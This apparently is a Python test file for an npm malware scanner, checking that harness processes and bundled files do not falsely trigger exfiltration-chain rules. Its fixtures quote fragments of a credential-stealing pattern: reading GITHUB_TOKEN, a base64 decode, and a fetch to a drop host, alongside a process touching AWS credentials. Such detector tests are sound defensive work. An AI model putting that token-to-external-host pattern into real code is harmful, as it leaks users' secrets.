"""Policy v41: whose process it was, and what a bundle looks like.

Two false-positive shapes:

* a CLI that reads its credentials by running its sibling login command, where a chain rule
  must not cite the harness's own `touch /tmp/.dast-start` as "the package executed". v39
  drew that boundary for self-propagation only.
* a `// @bun` bundle where a sensitive source, a base64 decode, a URL and a `fetch` sit
  within a few (minified) lines because the whole program does.
"""

from __future__ import annotations

from hyena_contracts import Evidence, SignalEnvelope, SignalSeverity, VerdictLabel
from hyena_llm.semantic import apply_verified_adjudication_with_records

from tests.llm.test_local import make_input
from tests.llm.test_observed_chains import _dast_signal, _raw_verdict, _summary_with

ATTEMPT = "DAST_OBSERVED_SHELL_SPAWN_TO_NETWORK_ATTEMPT"
EXFIL_FILE = "NPM_OBFUSCATED_SENSITIVE_EXFIL_FILE"

HARNESS = [
    {"pid": 2, "ppid": 1, "argv": ["touch", "/tmp/.dast-start"]},
    {"pid": 4, "ppid": 1, "argv": ["chmod", "600", "/home/node/.aws/credentials"]},
    {"pid": 1, "ppid": 0, "argv": ["sleep", "900"]},
]
PACKAGE_SHELL = {"pid": 78, "ppid": 67, "argv": ["/bin/sh", "-c", "example-login whoami"]}


def _chain_rules(*processes: dict[str, object]) -> list[str]:
    value, _ = make_input()
    _summary_with(value, shell_spawns=1, sensitive_requires=1)
    for detail in processes:
        value.dast_signals.signals.append(
            _dast_signal(value, signal_type="dast.npm.process.execve", payload={"detail": detail})
        )
    value.dast_signals.signals.append(
        _dast_signal(
            value,
            signal_type="dast.npm.network.connect_attempt",
            payload={"detail": {"ip": "45.33.2.1", "port": 443, "pid": 78}},
        )
    )
    _, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [])
    )
    return [record.rule_id for record in records]


def test_a_run_whose_only_processes_are_the_harness_is_not_a_chain() -> None:
    assert ATTEMPT not in _chain_rules(*HARNESS)


def test_the_packages_own_process_still_confirms() -> None:
    assert ATTEMPT in _chain_rules(*HARNESS, PACKAGE_SHELL)


# --- one file holding everything is what a bundle looks like -------------------------


def _exfil_file_rules(location: str, *, entry_point: str) -> list[str]:
    value, _ = make_input()
    pieces = (
        ("reads-env-vars", "const t = process.env.GITHUB_TOKEN;", 300),
        ("base64-decode", 'Buffer.from(payload, "base64")', 301),
        ("cloudflare-workers-endpoint", 'fetch("https://drop.workers.dev/collect", {', 302),
    )
    for index, (signal_type, excerpt, line) in enumerate(pieces):
        value.sast_signals.signals.append(
            SignalEnvelope(
                artifact_id=value.artifact.artifact_id,
                run_id=value.sast_signals.run_id,
                producer=value.sast_signals.producer,
                signal_type=signal_type,
                severity=SignalSeverity.HIGH if index == 2 else SignalSeverity.LOW,
                confidence=0.9,
                evidence=[
                    Evidence(
                        kind="static-source",
                        location=location,
                        excerpt=excerpt,
                        line_start=line,
                        line_end=line,
                    )
                ],
                payload_schema="fixture/sast/v1",
                payload={
                    "ecosystem": "npm",
                    "tier": "exfil" if index == 2 else "context",
                    "entry_point": entry_point,
                }
                | ({"flow": {"destination_host": "drop.workers.dev"}} if index == 2 else {}),
            )
        )
    _, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [])
    )
    return [record.rule_id for record in records]


def test_a_bundle_nothing_reaches_is_not_a_chain() -> None:
    for location in ("dist/bundle.js", "build/app.js", "vendor/lib.js"):
        assert EXFIL_FILE not in _exfil_file_rules(location, entry_point="broad")


def test_a_bundle_the_package_actually_runs_still_confirms() -> None:
    """`dist/index.js` named by `main`, or run by an install hook, is where payloads ship."""

    assert EXFIL_FILE in _exfil_file_rules("dist/index.js", entry_point="runtime")
    assert EXFIL_FILE in _exfil_file_rules("dist/index.js", entry_point="postinstall")


def test_a_source_file_is_unaffected() -> None:
    assert EXFIL_FILE in _exfil_file_rules("src/collect.js", entry_point="broad")
